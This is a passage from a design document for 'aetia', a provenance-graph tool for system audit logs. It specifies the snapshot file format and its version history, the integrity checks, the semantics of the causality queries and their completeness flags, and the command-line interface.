- Little-endian only; other byte orders are rejected explicitly.
- `format_version` is **12**, and a mismatch is a hard error. No migrations in
  v0.1. Each bump is forward-only: version 12 reads no version 11 file, and a
  binary built for an older version refuses a version 12 file by the
  magic-and-version check rather than misreading a shorter report block.
  Version 12 broke for the names of a file (id 92) and the `Rename` edge kind, which took
  the report block from 456 to 464 bytes. The rows are in order of node, then of time, and
  hold all names of a file that had several, the first one too. The path index has an
  entry for each name.
  Version 11 broke for the host a node is from: a string column (id 17) and a list of
  the hosts with their node counts (id 91), and the per-attribute conflict count grew
  to 14 slots, taking the report block from 448 to 456 bytes. `open` refuses a host
  list that is out of order, names an empty host or counts more nodes than there are.
  Version 10 broke for the `UnixSocket` node kind and the `ConnectUnix` edge kind.
  Version 9 broke for the attribute-conflict histogram and the located sample:
  the report block grew from 328 to 432 bytes for a 13-slot per-attribute
  count, and a new section (id 90, 12-byte rows) carries the sample, capped at
  four conflicts per attribute; a version 8 snapshot is rebuilt, not converted.
  Version 8 broke for the `Group` node kind and the `RunsAsGroup` edge kind,
  which grew both per-kind arrays in the report block by one slot, and for the
  `NodeGid` section that carries the gid a group node stands for; a version 7
  snapshot is rebuilt, not converted.
  Version 7 broke for the three fidelity counters, which record what the build
  qualified (values dropped, records assumed, entities weakly keyed); version 6
  broke for the `deduped` flag below, which records whether the edge
  table was collapsed; version 5 broke for the edge offset CSR
  (`edge_offset_start`, section id 25,
  with `edge_offset` re-read as the flat array it indexes), so an edge carries a
  list of source offsets; version 4 broke for the input manifest section; version 3 broke for the
  `truncated` flag below; version 2 broke for the
  `PipeWrite`/`PipeRead` edge discriminants, the wider per-kind edge block, and
  the severance sections. Snapshots are regenerable build artifacts, excluded
  by `.gitignore`, so a break costs a rebuild; no reserved padding is carried,
  because reserved bytes would be a guess at the next field.
- Header and section table (including their CRCs) are validated on every open,
  which is O(1). Full per-section CRC verification runs only under `--verify`,
  on `inspect` and on the five query commands; hashing gigabytes on every query
  would destroy the fast-open property that motivates the snapshot. `eval` runs
  it unasked, because it reads the whole file for the fingerprint regardless.
  `Graph::verified` records that it ran and passed, and every renderer reads it
  from there, so an answer cannot claim a check that did not happen.
- What `open` does not check is checked at use. An accessor that meets a value
  no sound snapshot holds (an index out of range, an unknown kind, an adjacency
  entry filed under a node the edge does not touch, a node on a host the host
  list lacks) drops it and notes the section, and `Graph::check_reads` reports
  the first one. Every query command and `eval` asks it last and refuses with
  exit 1, because an answer missing the dropped entry would read as a whole one.
  An edge whose kind does not permit its endpoints' stored kinds is NOT such a
  value: an entity id reused under a second kind keeps the first, so a sound
  graph can hold one.
- An adjacency entry is met INSIDE the time bound, never outside it. Each
  direction binary-searches a node's entries by the timestamp of the edge each
  names, so an entry whose edge cannot be read has no key to sort by. Counting
  it as past the bound cut the slice there and took every entry behind it along,
  silently: a backward query then called its target a root, with its whole
  ancestry gone and `complete: true` on the answer. Rot moves no entry, since
  the order is the one a sound file's timestamps gave, so an entry that would
  have been admitted still lies inside the admitted prefix, where the test above
  meets it and notes it.
- Three of those checks look at more than one value. The starts in the edge-offset
  index must never decrease, because two runs that are each in range can still
  overlap, and nothing in either shows it. The keys of the path, pid and entity
  indexes must be in order, because a binary search over keys that are not does
  not fail: it walks the wrong way and reports that nothing in the graph carries
  that path, pid or entity, which is the worst answer this substrate can give.
  The file names have been checked this way from the start, and these three now
  are too. Each is one linear pass, made on the first lookup or the first read
  of an edge's evidence and not by `open`. And once anything has been
  noted, adjacency yields nothing more: the answer is already refused, and
  walking on is what would let a crafted file cost nodes times edges.
- Loading is `mmap` plus header validation plus zero-copy slice casts via
  `bytemuck`; queries re-parse nothing. Opening is O(1) plus page faults
  except for one linear check: the string blob is UTF-8 validated once, so
  the mapped `text()` accessor can use `from_utf8_unchecked` afterwards.
  That cost is bounded by the blob, not by the file, and the columns are
  where everything large lives. It is paid because `text()` has no other
  place to fail, and an invalid blob would otherwise make every string read
  as empty: `nodes_by_path("")` would answer with every path-bearing node
  and every other lookup with none, silently. An earlier version of this
  bullet claimed opening was O(1) outright, which the reader has not been
  true to since the blob check landed.

**A snapshot is replaced, never overwritten.** `write_snapshot` writes a new file
beside the old one, flushes it, and gives it the old one's name. A query that has
the old file mapped keeps reading it. In 0.9.0 and before the file was emptied and
refilled, which on Linux killed such a query with a bus error (25 of 60 in one
measurement) and on Windows made the build fail. Taking a name asks no permission
of the file that had it, so a file the user may not write is refused first; the
mode, and where allowed the owner and group, are carried over; a link is followed;
and what is not a regular file is written to directly.

**`IngestReport` is a typed binary section, not JSON.** Text serialization
inside the snapshot would put key ordering, escaping, and whitespace on the
critical path of byte-identical reproducibility. Fields: source name, adapter
version, events seen/mapped/dropped/malformed, per-kind counts, attribute
conflicts, duplicate-edge ratio, the severance counts, the applied `--limit` as
a value and a presence flag, whether the read was truncated, whether the edge
table was deduplicated, and the input
manifest (below). JSON remains
an export and display format via `aetia inspect --format json`.

**The report says whether the read was complete.** `ReportBlock` stores
`truncated` as a `u64` holding 0 or 1, the way `limit_present` already encodes a
bool in a `Pod` struct, and that slot is what moved the format version to 3:
the struct is `#[repr(C)]` with no reserved padding, so a new field changes its
size. The flag has to be stored, because a frozen graph cannot reconstruct it at
any price: it exists only at build time and nothing in the snapshot implies it.
`severed_nodes` is the precedent for persisting a build-time fact so that
`inspect` can answer after the build, not for leaving one to be derived. It is
kept distinct from `limit_applied` for a CADETS read, because there one is a
decode error that ended the read and the other is a bound the operator asked
for; conflating them is the confusion Appendix A §2 exists to prevent. The
flag itself means only that the read is not known to have reached the end of
its input: a decode error sets it, and so do any follow stop, a `--limit` that
cuts an auditd file, and any stream stop other than `eof`. A limit or idle stop
is not damage; a rotation or error stop may be, and the stop reason in the
build report says which. Under `--follow --limit N` both flags are set on every
snapshot, whichever stop fired first, so `truncated` alone says nothing about
damage. A read that nothing cut short, such as a read-once auditd build with no
cap, leaves the flag false: so `read: complete` means no adapter reported a
truncated read, not that the input was proven whole, and a stream that reached
`eof` says only that its writer closed it. A followed auditd build always sets
it, including after an idle stop over a log that had in fact ended, because the
reader cannot tell a quiet log from a finished one.

**The report says whether the edge table was collapsed.** `ReportBlock` stores
`deduped` as a `u64` holding 0 or 1, in the slot immediately after `truncated`,
and that slot is what moved the format version to 6 — by the same argument, and
for the same reason, as `truncated` moved it to 3. The flag is a property of how
the build was run, not of the telemetry: it records whether `dedupe_edges` ran,
which on the command line means the default was left in place rather than
overridden with `--no-dedupe`. Storing it is not optional, because
`duplicate_edges` is counted
**before** the collapse: on a deduplicated snapshot it can exceed the edge count,
and without the flag that inversion cannot be told from a broken counter. Nor can
the flag be reconstructed from the columns. Scanning for an edge carrying more
than one offset answers a different question and answers it wrongly in the case
that matters — a deduplicating build over a trace with no exact duplicates
collapses nothing and is then indistinguishable from a plain build, which is
precisely when an operator needs to know which switch was thrown. The default
makes that argument stronger rather than weaker: a command line that says
nothing about deduplication has performed one, and this flag is the only thing
in the snapshot that says so.
`inspect` reports the flag
beside `duplicate edges`, the line it qualifies, and the query document carries
it in `provenance` (§7).

**The snapshot records what it was built from.** Section `manifest` holds one
fixed-size row per input, in the order the inputs were given:

```rust
#[repr(C)]
pub struct ManifestEntry {
    pub name: u32,      // string-blob id of the input's file name
    pub _pad: u32,
    pub records: u64,   // source records read from this input
}
```

It is `Pod` like every other section's element, so it follows the shape the
severance sections set: variable-length facts live in a section of fixed-size
rows with their strings interned in the existing blob, not in `ReportBlock`,
which is fixed-size and cannot hold a list. It is O(inputs), not O(edges), and
costs nothing measurable. A single-input build writes a one-row manifest; the
auditd adapter writes none, so its snapshot reports no inputs. `inspect` prints
the manifest (§7), so a snapshot states what it was built from after the
console output is gone, which is the same reason `truncated` is stored.

Two properties of the rows are deliberate. `name` is the input's **file name,
not its path**: a manifest is evidence about the trace, not about one machine's
directory layout. And `records` counts the records actually read, so under
`--limit` or after a decode error the inputs the read never reached are
recorded with **0**, and a zero does not say whether the input was empty or
never reached. The counts sum to the records the read consumed; they are not a
claim about how large each file is.

Adding the section moved `FORMAT_VERSION` from 3 to 4, which is why the version
paragraph above names it. Like the earlier bumps it is forward-only with no
migration: a version 4 binary refuses a version 3 snapshot, and rebuilding
from the original input is the upgrade path.

The report contains **no wall-clock build time and nothing that identifies the
machine that ran the build**; the hosts it lists are the ones in the log. Either
would make the snapshot differ between two runs over identical input and break
the byte-identical guarantee. Build timing belongs to `aetia-bench` output, not
to the artifact.

The report travels **inside** the snapshot. A graph that cannot explain its own
construction has no standing to explain anything else.

### Storage envelope

For roughly 30M edges: edge columns approximately 0.75–1.0 GB (`src` u32
~120 MB, `dst` u32 ~120 MB, `kind` u8 ~30 MB, `ts` i64 ~240 MB, `offset` u64
~240 MB, plus 4 bytes per edge for the offset start index, which a
deduplicated build recovers many times over); bidirectional CSR adds roughly 240 MB of edge indices (120 MB per
direction) plus about 8 bytes per node of offsets. With nodes, strings, and
indexes, the expected snapshot is in the 1.5–2+ GB range and is memory-mapped
rather than loaded.

These are envelope figures for planning only. The authoritative numbers come
from `aetia-bench`, not from architectural estimation.

### Layout privacy

The mapped layout is never public. Consumers see `graph.node(id)`,
`graph.edge(id)`, `graph.outgoing(...)`, `graph.incoming(...)` — never
`out_offsets()` or raw byte accessors. The physical format is an implementation
detail; the provenance and query semantics are the product.

## 6. Query Engine (`aetia-query`)

### The public graph contract

```rust
impl Graph {
    fn node(&self, id: NodeId) -> NodeView<'_>;
    fn edge(&self, id: EdgeId) -> EdgeView<'_>;
    fn incoming(&self, id: NodeId, at_or_before: Timestamp) -> impl Iterator<Item = EdgeView<'_>>;
    fn outgoing(&self, id: NodeId, at_or_after: Timestamp) -> impl Iterator<Item = EdgeView<'_>>;
    fn nodes_at_path(&self, path: &str) -> Vec<NodeId>;   // a Windows path in any case
    fn nodes_by_path(&self, path: &str) -> &[NodeId];     // spelled so
    fn nodes_by_pid(&self, pid: u32) -> &[NodeId];
    fn node_by_entity(&self, id: EntityId) -> Option<NodeId>;
    fn counts(&self) -> Counts;
    fn report(&self) -> &IngestReport;
}
```

The time bound is a **parameter of the accessor**, not a filter applied after
enumeration. It resolves to a binary search over the timestamp-sorted adjacency
built in section 5, and that fact stays behind the API.

### Time-respecting backward traversal

```
frontier ← {(target, T)}
best[n]  ← latest t_max at which n has been reached
while frontier not empty:
    (n, t_max) ← pop
    for e in graph.incoming(n, t_max):        // binary search, no scan
        if e.ts > best[e.src]:                // relaxation, not a visited set
            best[e.src] ← e.ts
            record edge
            push (e.src, e.ts)
```

A plain visited set would be incorrect: a node reached later has a wider
admissible time window, so it is not final when first reached. The sketch
above discharges that by re-expanding; "Frontier order" below discharges it
by taking the widest bound first when no depth budget is set, which expands
each node once, and by expanding each node once per level when one is set.
Under either order, when no node or edge budget fires it returns the same
answer.
Termination follows from `best[]` increasing monotonically per node over a
finite set of timestamps. `descendants` is the exact mirror over `outgoing`
with the inequality reversed.

### `why(n, T)`

1. Time-respecting backward closure from the target at time `T`.
2. Classify terminals: **true roots** (no time-valid incoming edge) versus
   **truncated frontier** (a budget was reached).
3. Emit both, labeled distinctly, with `complete: bool`.

A third terminal category, `severed_at`, holds nodes the walk stopped on whose
edges in the direction of travel were dropped at ingest, or were never in the log:
CADETS often does not say what is on the other side of a unix socket (Appendix A). It is disjoint from
`roots` and `truncated_at` by construction, and a node in it is never reported
as a root: the explanation stops there because data is missing, not because
nothing came before.
Severance marking does not depend on record order: a drop whose attribution
arrives before its node's first event is deferred and applied when the graph is
frozen. `unattributable_drops` counts only attributions naming entities no
mapped edge ever named, so the severance could not be placed on a node.

`complete` is false when a budget truncated the walk or when `severed_at` is
non-empty. The rule is frontier-only: a drop on a node the walk passed
*through* does not affect `complete`, because the explanation did not stop
there and so nothing is missing from it. On a real trace unmapped events are
everywhere, and a rule that flipped `complete` for any drop touching any node
in the answer would make every answer incomplete and the flag worthless.
`complete: false` means "this answer stops somewhere it should not", never
"this file had drops".

`severed_at` is computed whether or not the query labels roots: `ancestors` and
`descendants` do not classify, but their `complete` must be honest too.

**One gap class attributes nothing, pipe creation on CDM18. It was parked, and
no longer is.** Severance is attributed only for event types the adapter models
as influence, so a dropped bookkeeping event marks nothing. When the type is
directional but the model has no edge for the object it names, the CADETS
adapter discriminates on the (CDM release, type, object kind) combination.
Exactly one combination attributes nothing: `EVENT_CREATE_OBJECT` on a `Pipe`
read from CDM18. The drop is still counted and named in the breakdown, but it
loses nothing by this design's own argument: the fork edge already carries the
link between the processes sharing the pipe, which is why there is no
`PipeCreate`. The type alone cannot say so, because the same type maps to
`Create` on a `File`. Every other such combination still attributes both ends.

This pair was once left attributed, for three reasons. Each is answered here
rather than dropped.

*"The blast radius is small and the frontier-only rule absorbs most of it."* The
expectation was that a process that created a pipe has outbound edges, and a
pipe with a real `PipeWrite` has an inbound one, so neither would usually be a
terminal. The real DARPA E3 CADETS trace did not bear that out. On the
documented query, `why path:/tmp/vUgefal`, measured 2026-12-24 on a format 10
rebuild, `EVENT_CREATE_OBJECT on Pipe` was the reason on all 11 of the 11
severed frontiers. The rule absorbed none of it there.

*"Narrowing it would require a hand-maintained table of excluded (type, kind)
combinations"*, a kind of drift this project had been bitten by three times
(section 4's direction table against its executable test, the adapter's
`EXPECTED` table against `edge_for`, and `sides` against `edge_for`). The
exclusion is one explicit pair, in `attribution_for_unrepresentable`, and
`a_directional_pair_is_empty_exactly_when_it_is_the_documented_exclusion` holds
it to an equivalence on both releases: a directional pair attributes nothing if
and only if it is that pair read from CDM18, and a failure names what drifted.
The test checks that every type in `EXPECTED` is among the ones it walks, and
an exhaustive `match` makes a new `NodeKind` a compile error until that match
is revisited. One gap remains: a directional type added to `sides` alone, with
no `edge_for` arm, is not noticed. Such a type would over-attribute, so the gap
can never produce a falsely complete answer. The exclusion is deliberately not
derived from `edge_for`, which also declines pairs that lost a real flow, such
as a socket send against a `Pipe`.

*"The error is in the safe direction: it can only make an answer look less
complete than it is, never more."* This was the strongest of the three, and the
change gives it up for this pair on CDM18. The premise above is now
load-bearing: if a created pipe does lose causality, answers now look complete
when they are not.

**The exclusion stops at inherited channels, because the argument does.** The
fork edge accounts for a channel the processes inherited, not for one they reach
by name. CDM18, which the DARPA E3 trace uses, has one pipe-like object,
`UnnamedPipeObject`, which is not reachable by name. CDM20 replaces it with
`IpcObject`, whose pipe and socket subtypes all map to `Pipe` (Appendix A). There
the exclusion takes `IPC_OBJECT_PIPE_UNNAMED` and `IPC_OBJECT_SOCKET_PAIR` alone.
`IPC_OBJECT_SOCKET_PATHNAME`, `IPC_OBJECT_SOCKET_ABSTRACT` and
`IPC_OBJECT_PIPE_NAMED` are reached by name by processes with no fork
relationship, so creating one attributes both ends. An unnamed socket is arguably
inherited too and is treated as named, which errs in the safe direction. The node
does not carry the subtype; the adapter keeps it while it reads.

**Known limitation: severance carries no timestamp.** A drop is a property of a
node, not of a point in time, so a record dropped at `ts 9000` makes
`why(target, at=100)` incomplete even though the edge it lost could never have
been admitted at that observation time. The error is one-sided — an answer is
never falsely complete, only pessimistically incomplete — so it is not a
correctness break, but it is the time-respecting standard the rest of the
engine holds to, not yet applied to completeness. Carrying a timestamp per
attribution and filtering severance by the observation time is post-v0.1 and
deliberately not attempted here.

**Honest statement of where the reduction comes from.** Under an exact closure
every reached node already lies on a root-to-target path, so a "prune to
root-anchored paths" step is degenerate. It has effect only under budget
truncation or edge-kind filtering. The reduction in result size in v0.1 comes
from the **time filter**, not from pruning. Any claim otherwise would be
contradicted by the benchmark.

### `path(a, b, start_at)`

```
Goal:        one fewest-hop path from a to b
Constraint:  edge timestamps non-decreasing along the path; first edge ts >= start_at
Selection:   among equal-hop valid paths, a deterministic total tie-break
Output:      nodes, edges, hop count, start_ts, end_ts, complete, severed_at
v0.1:        no path count, no k-path enumeration
```

`start_at` is **required**. `path` has two endpoints and no natural observation
time, and inferring `now()` would be meaningless over a recorded trace.

**What `complete` means for `path`.** `path` walks forward in time, so the
severance that matters is `severed_outbound`: edges leaving a node that are
missing from the graph. A node is **expanded** when the search enumerated its
outgoing time-valid edges. The rule is one sentence: `complete` is false if and
only if some expanded node had outbound edges missing. It covers
both outcomes:

| outcome | `complete` | what it asserts |
|---|---|---|
| route found, nothing severed | true | a fewest-hop time-respecting route |
| route found, severance expanded | false | a route, but a shorter one may be hidden |
| no route, nothing severed | true | no route exists in this graph, and the graph is whole here |
| no route, severance expanded | false | no route in this graph, and the absence is unproven |

A negative is therefore never a bare "no path": it says whether the graph was
whole where the search looked. `from == to` is a zero-hop route that expanded
nothing, so it is complete. The result is a `PathAnswer`: `route: Option<Path>`
(`None` means no route in this graph, never "no route happened"), `complete`,
`severed_at` (sorted ascending), and `stats`. `Path` is the route alone.

**This is deliberately not the closure rule, and the difference is not drift.**
`closure.rs` counts only terminals as severed: a severed node the walk
terminated on is a severed frontier, and one it passed through is not. That is
right for a closure and wrong for a path. A closure's answer is a node set, and
a severed interior node still contributed its surviving edges to that set, so
the answer is diminished at the frontier and not in the middle. A path's answer
is an existence and minimality claim, which any dropped edge anywhere in the
explored region can falsify: that edge could have been the route, or a shorter
one. Different claims, different rules. Do not unify them. The implementation
carries the same warning at the point where `path` collects severance.

**How conservative the rule is.** Less than it sounds. The search stops when the
target appears at level *k*, having expanded only levels 0..*k*-1, so severance
deeper than the answer is already excluded. The one remaining over-report is
severance at level *k*-1, which could hide a route of length *k*: equal, not
shorter. That is one level of conservatism, bounded and accepted in preference
to tracking a per-level severance set. A test pins it so it cannot widen
silently.

**Invariant, and a third source of incompleteness.** A non-empty `severed_at`
implies `!complete`. The converse does not hold. The reconstruction walk has
four defensive exits (step guard exceeded, missing level entry, missing
predecessor pointer, final `cursor != from` check). They fire after a route was
found and exist so a violated internal invariant fails closed. Each reports
`route: None` with `complete: false`, and `severed_at` as measured, which may be
empty. Reporting `complete: true` there would assert an absence the search had
already disproved, and it is reachable only through a bug, which is when a wrong
claim does the most damage.

**Aggregation.** The CLI resolves both selectors and searches every `(from, to)`
pair, keeping the fewest-hop route. `complete` is the conjunction over all pairs
searched and `severed_at` the sorted, deduplicated union: a hidden route in any
pair could have been the shortest or the only one, so one incomplete pair makes
the answer incomplete even when another pair returned a route.

**CLI.** `path` takes `--fail-on-truncated` like the other queries and exits 3
when the answer is not complete. A negative is not an error and exits 0 without
the flag, so a consumer can tell "no route exists" from "the tool broke"; the
exit-code table in §7 already assigns 3 to a severed frontier and needed no
change. `path` has no budgets, so truncation cannot arise and `truncated_at` /
`truncation_reason` have no meaning for it. If budgets are ever added,
completeness will need a truncation arm.

**Output shapes.** All four formats report the same facts, they state
completeness on **both** outcomes, and the statement is in the primary output,
not a footnote. Reporting completeness only when it is false would leave a
reader to conclude "no warning, therefore proven" — the inference this whole
concept exists to abolish — so a proven absence says so out loud, exactly as
the closure renderer's footer prints `complete: {bool}` either way.

- *JSON.* Every outcome emits exactly one result element, so
  `.results[0].result.complete` works for every query and outcome, and a
  consumer never branches on document shape. `nodes` and `edges` are present and
  empty on a negative, never absent. `result` holds the answer's own properties:
  `complete`, `hops`, `start_ts`, `end_ts` (null on a negative) and `route`,
  which is `{"from": <id>, "to": <id>}` naming the resolved pair the route
  belongs to (the selectors may each match several nodes) and is null on a
  negative. Not "scalars" — `route` is an object, so the split is per-node lists
  against the answer's own properties, and not by JSON type.
  `severed_at` and `severed` are siblings of `nodes` and `edges`, not fields of
  `result`, and render exactly as the closure renderer renders them: `severed_at`
  is an array of bare node ids, and `severed` is a sibling array of
  `{node, direction, reason}` objects. `direction` says what the node LOST and
  is derived from its severance flags by the same code the closure queries use,
  never from the direction the search was walking: a node severed both ways
  reads `both` from `path` exactly as it does from `why`, and a consumer reading
  `.severed[].direction` gets the same kind of thing from every query. A node
  enters path's `severed_at` because it is severed outbound, so from `path` the
  value is `outbound` or `both` and never `inbound`; it is emitted anyway so a
  consumer need not know which query produced the document. `reason` is read
  from the node it belongs to, not from the first severed node. Both arrays are
  present and empty on a complete answer.
- *Text.* Every answer carries a one-line `complete: <bool>` statement naming
  the cause and the consequence, worded for existence on a negative ("so this
  absence is proven" / "unproven") and for minimality on a route ("so no shorter
  route is hidden" / "so a shorter route may exist that this graph cannot show").
  **The complete arm carries a bound and the incomplete arms do not**: a drop
  leaves a severance mark only where it named the entity it severed, so one that named
  nothing marks no node and the premise is satisfied partly by the adapter’s
  silence. The statement says so (`a drop that named nothing marks no node and is
  not counted here`) as its own clause, because the consequence differs by query
  and no appended phrase parses after both. Measured on 20,000 CADETS records,
  where the build reported `drops naming nothing: 9423` of 9,549 unsupported
  events and this line still read "so this absence is proven" unqualified. A
  claim of proof can be overstated; a claim of doubt cannot, which is why the
  unproven arms are left alone.
  An incomplete answer follows it with one `severed:` line per node, using the
  same node label and drop reason the closure renderer uses, each node's reason
  read from that node. The line is never broken mid-sentence: a renderer that
  wraps at a fixed point is not wrapping, and the terminal does it better. On a
  route the statement precedes the route, so a reader who stops at the first
  screenful still sees it.
- *GraphML.* `d_complete` is emitted on every outcome, and a negative is a
  `<graph>` with no hops that still carries it, the query echo and any severed
  nodes (§13.4.5). It carries no explanatory sentence: a document is read by a
  program, which branches on the boolean, and the `<desc>` states what a
  consumer must not conclude from the edge set.
- *Dot.* The graph label carries the same statement, from the same shared
  wording so the picture and the text cannot disagree about one answer. Severed
  nodes on the route are marked as the closure renderer marks a severed
  frontier, each with its own drop reason. Severed nodes the search expanded but
  the route never visits are counted in the statement and not drawn. A negative
  has no graph, so its "no path" label carries the statement.
- *The third cause.* On the reconstruction-failure arm — `!complete` with
  `severed_at` empty — the text and dot statement says the search found a route
  it could not reconstruct, and does not borrow the severed-count wording (which
  would read "0 expanded nodes had ...") or the negative's word "absence" (that
  arm fires only after a route was found).

`--stats` for `path`, path counting and k-path enumeration remain deferred.

The traversal state is `(node, arrival_time)`, not `node`. Given
`A -10:00-> X`, `A -10:10-> X`, `X -10:05-> B`, marking `X` visited on the
10:10 arrival would incorrectly declare `B` unreachable. The search is
level-synchronous by hop count, retaining for each node the earliest arrival
time achieved so far and re-expanding a node when a strictly earlier arrival is
found. Earliest arrival dominates: it admits a superset of subsequent edges.

**No path count in v0.1.** With duplicate telemetry edges preserved, "distinct
path" has at least three defensible definitions (per `EdgeId`, per
`(src, dst, kind)`, per `(src, dst, kind, ts)`), one of which would import
display semantics into the query layer. Counting is deferred until workloads
justify a documented definition.

### Result types

Closure queries return `Subgraph`; `path` returns `PathAnswer`. They are
different concepts and are not forced into one container for superficial
uniformity.

`PathAnswer` is what a caller receives, and `Path` is the route alone inside
it: whether the route can be believed is a property of the SEARCH, of what it
could and could not see, not of the route, so it lives on the answer and not on
the path. That split is also why `Path` carries no `stats` — the search
performed work on every exit, including the ones that return no route at all.

```rust
pub struct Subgraph {
    nodes: Vec<NodeId>,             // sorted, deterministic
    edges: Vec<EdgeId>,             // sorted, deterministic
    target: NodeId,
    at: Timestamp,                  // the observation time actually used, echoed
    roots: Vec<NodeId>,
    truncated_at: Vec<NodeId>,
    severed_at: Vec<NodeId>,
    truncation_reason: Option<TruncationReason>,  // MaxNodes | MaxEdges | MaxDepth
    complete: bool,
    stats: QueryStats,
}

pub struct QueryStats {
    nodes_in_result: u64,           // size of the ANSWER, not work done
    frontier_pops: u64,             // expansions performed, re-expansions counted
    edges_examined: u64,
    depth_reached: u32,
    elapsed: Duration,
}

pub struct PathAnswer {
    route: Option<Path>,            // None means no route IN THIS GRAPH
    complete: bool,
    severed_at: Vec<NodeId>,        // sorted ascending; non-empty implies !complete
    stats: QueryStats,
}

pub struct Path {
    nodes: Vec<NodeId>,             // source first, target last
    edges: Vec<EdgeId>,             // edges[i] connects nodes[i] to nodes[i + 1]
    start_ts: Timestamp,
    end_ts: Timestamp,
}
```

The implication on `severed_at` is one-directional: non-empty implies
`!complete`, and the converse does not hold, because the reconstruction guards
report `complete: false` with `severed_at` as measured, which may be empty.

`nodes_in_result` and `frontier_pops` are separate because they measure
different things: a query that sets `max_depth` expands a node once per level
it appears at, so a node reached at several levels costs several expansions
(see "Frontier order" below). `frontier_pops` is the work metric;
`nodes_in_result` is the size of the answer, and is never zero for an answer
that has nodes in it.

`stats.elapsed` exists for the benchmark harness and never enters comparison,
output hashing, or machine-readable results.

### The five queries

| Query | Definition |
|---|---|
| `ancestors(n, T)` | backward closure, terminals unlabeled |
| `descendants(n, T)` | forward closure, mirror algorithm |
| `why(n, T)` | backward closure plus terminal classification |
| `impact(n, T)` | forward closure plus terminal classification |
| `path(a, b, start_at)` | one fewest-hop time-respecting path |

`why` and `impact` are thin labeling layers over the two closures. There is one
traversal implementation, mirrored — not five algorithms.

### Budgets

`max_nodes`, `max_edges`, `max_depth`. All deterministic. A node budget alone
does not protect against a two-node subgraph carrying forty thousand edges,
hence the separate edge budget. **No wall-clock budget**: a query whose result
depends on machine load is not reproducible.

### Frontier order

The closure holds its frontier in one of two orders, chosen by `max_depth`.

| `max_depth` | Frontier order |
|---|---|
| `None` | by time bound, widest first; ties by ascending `NodeId` |
| `Some(_)` | level-synchronous; one expansion per node per level; first-discovery order within a level |

The widest bound is the largest for a backward walk, because `incoming(n, b)`
admits `ts <= b`, and the smallest for a forward walk, because `outgoing(n, b)`
admits `ts >= b`. The tie-break is a contract and not an implementation
detail: `BinaryHeap` does not specify the order among equal keys, and both the
gated work counters and every budget-truncated answer depend on it. The
within-level order of the `Some(_)` row is a contract for the same reason: a
budget-truncated answer depends on it.

Bound order is sound because a bound is monotonic along a walk: an edge is only
followed to a bound no wider than the one it was reached at. When a node is
popped, no entry still in the frontier can widen its bound, so that bound is
final and the node is expanded once. The `ancestors` sketch earlier in this
section says a plain visited set would be incorrect because a node reached
later has a wider admissible window. Bound order meets that requirement by
ordering the walk so the widest window comes first, instead of by
re-expanding.

Three claims follow, and they are scoped separately on purpose.

1. One expansion per node holds whenever `max_depth` is `None`, whether or not
   a node or edge budget is set.
2. The two orders agree on the answer only when no node or edge budget fires,
   because an edge admissible at a narrower bound is also admissible at the
   widest one and the answer is a set. A node or edge budget truncates a
   differently ordered discovery, so a budgeted answer may contain different
   members. On the benchmark workload `why` under `max_nodes: Some(8)`
   returned nodes `[0, 4, 21, 29, 50, 52, 65, 150]` before and
   `[0, 21, 27, 29, 44, 50, 52, 65]` after, and `aetia-bench` pins the latter
   by id.
3. A query with a depth budget keeps its answer when no node or edge budget
   fires, and keeps its level-synchronous order. It expands each node once per
   level rather than once per improving bound. If a node or edge budget does
   fire, it truncates a discovery order that level collapse has changed, so
   the members may differ; that combination is unmeasured. It does NOT get
   one expansion per node: a node that appears at two levels is expanded
   twice. That residual is real and measured; see `e3-run.md`.

Measured on the six cases published at the time, expansions fell from 1026 to
82, 648 to 83, 350 to 8, 664 to 8, 515 to 60 and 166 to 140. In each the new
count equals that case's `nodes_in_result`. Five of the six set no budget and
none of their `nodes_in_result` moved, which is the evidence that those five
answers did not change. The sixth, `why_busiest_file_budgeted`, reports eight
nodes before and after and its members changed, which is claim 2 and is why a
count is not evidence of identity.

`depth_reached` is a `--stats` diagnostic and its value can differ between the
two orders. The level-synchronous order serves one level at a time, so it
takes the deepest level the walk served, and when `max_depth` is set that is
bounded by the cap. Bound order performs one expansion per node and so takes
the depth of the path that reached it at its widest bound. Nothing published
depends on it.

### Default observation time

`T` defaults to the target node's **last observed activity**, and every query
command echoes it in output. It is never silently `now()`.

**`eval` echoes it too, per anchor target, as of the evaluation document's
`schema_version` 3.** The document names each anchor by kind and selector and
then, for every node that selector resolved to, the entity it walked from and
the observation time the walk ran under — derived per node, and backward or
forward with the kind. That the anchors ran unbudgeted is stated once in
`methodology.budgets`, since it is constant by construction. A figure is
therefore reproducible from the document plus the snapshot it fingerprints,
without the label file and without this section.

This was a recorded gap until then, not a wording fix: the document's shape is
a versioned contract, so closing it was a schema decision. §9 carries what the
fields are and why the observation time is spelt as an integer there.

The two bounds are genuinely different and E3 shows it. §3.1 is anchored both
backward and forward on the same entity, and the document records
15:33:43.506157091 for the `why` walk against 15:31:49.886158284 for the
`descendants` walk — the node's last and first activity, nearly two minutes
apart. A reader reissuing the forward query under the backward bound would get
a different set, which is exactly what the gap used to hide.

## 7. Command-Line Interface (`aetia-cli`)

```
aetia build       <input>...|- [--source cadets|auditd|sysmon] -o trace.aetia [--strict] [--limit N] [--schema FILE] [--no-dedupe] [--dedupe: accepted, ignored] [--follow [--follow-idle MS]]
aetia inspect     trace.aetia [--verify] [--format text|json]
aetia why         trace.aetia <selector> [--host H] [--at TS]    [budgets] [--verify] [--format ...]
aetia ancestors   trace.aetia <selector> [--host H] [--at TS]    [budgets] [--verify] [--format ...]
aetia descendants trace.aetia <selector> [--host H] [--after TS] [budgets] [--verify] [--format ...]
aetia impact      trace.aetia <selector> [--host H] [--after TS] [budgets] [--verify] [--format ...]
aetia path        trace.aetia <from-selector> <to-selector> --after TS [--host H] [--verify] [--format ...]
aetia bench       <build|all> --out results.json [--scale N] [--seed N] [--iterations N] [--quick]
aetia eval        --snapshot <path> --labels <path> [--out <path>] [--format text|json]
```

`eval` is a **top-level** command, not `aetia bench eval`; §9 gives the reason
and records the deviation. `--snapshot` and `--labels` are both required and
neither has a default: there is no fallback to generated data, because an
evaluation of a snapshot nobody named would be a figure attached to nothing.
`--out` writes the evaluation document; without it only the chosen format is
printed. `--format` is `InspectFormat`, reused rather than redefined — `dot` is
meaningless for an evaluation and is therefore not offered.

`<input>...` is one or more files **in stream order**. One input behaves exactly
as it always did. Under CADETS, several are read as one logical trace: pass one
indexes entities across every input before pass two maps any event,
`source_offset` ordinals run continuously across them (§4), and a decode error
in any input stops the whole read and marks it truncated, because it is one
stream and records after a break are not a trustworthy continuation. Pass two reads from
each input as many records as pass one did, and if it gets fewer, the build is refused
and an existing snapshot stays: the entities would be those of the whole trace and some
of the events missing.

